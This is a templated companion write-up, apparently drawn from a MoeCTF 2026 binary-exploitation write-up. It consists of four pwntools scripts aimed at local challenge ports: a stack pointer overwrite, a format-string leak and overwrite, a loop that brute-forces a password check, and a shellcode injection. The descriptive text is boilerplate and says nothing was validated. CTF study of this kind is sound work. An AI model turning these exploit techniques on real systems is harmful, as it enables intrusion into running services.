# ezstl

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-03AAA429D36FF2BC`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/Lo4pca/Pwn.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Pwn.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

Public moectf 2026 write-up for ezstl.

## Concept

Reproduce the documented solution for ezstl and recover the flag.

## Objective

Reproduce the documented solution for ezstl and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
from pwn import *
p=remote("127.0.0.1",54414)
p.recvuntil("profile: ")
profile=int(p.recvline(keepends=True),16)
p.sendafter(": ",b'\x00'*0x30+p64(profile)+p64(profile+0x48)+p64(profile+0x50))
p.recvuntil("win: ")
win=int(p.recvline(keepends=True),16)
p.sendlineafter(": ",str(win))
p.interactive()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
from pwn import *
context.arch='amd64'
p=remote("127.0.0.1",50926)
def fmt(payload):
    p.sendlineafter("> ",'1')
    p.sendlineafter("line? ",str(len(payload)))
    p.sendafter(": ",payload)
    p.sendlineafter("> ",'2')
fmt("%79$p")
p.recvuntil("preview: ")
base=int(p.recvline(keepends=False),16)-0x151b
fmt(fmtstr_payload(10,{base+0x40b0:base+0x12f7}))
p.sendlineafter("> ",'3')
p.interactive()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
from pwn import *
def attempt(p):
    p.recvuntil(b'password: ')
    p.sendline(b'0')
    return b'wrong' not in p.recvline()
while True:
    p=remote("127.0.0.1",57885)
    if attempt(p):
        p.sendline("source fl*")
        p.interactive()
        exit(0)
    p.close()
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
from pwn import *
context.arch="amd64"
p=remote("127.0.0.1",57969)
shellcode=asm("""xchg eax,esi
mov edi,0x402048
syscall
""")
p.sendafter("> ",shellcode)
p.interactive()
```

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/Lo4pca/Pwn.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Pwn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
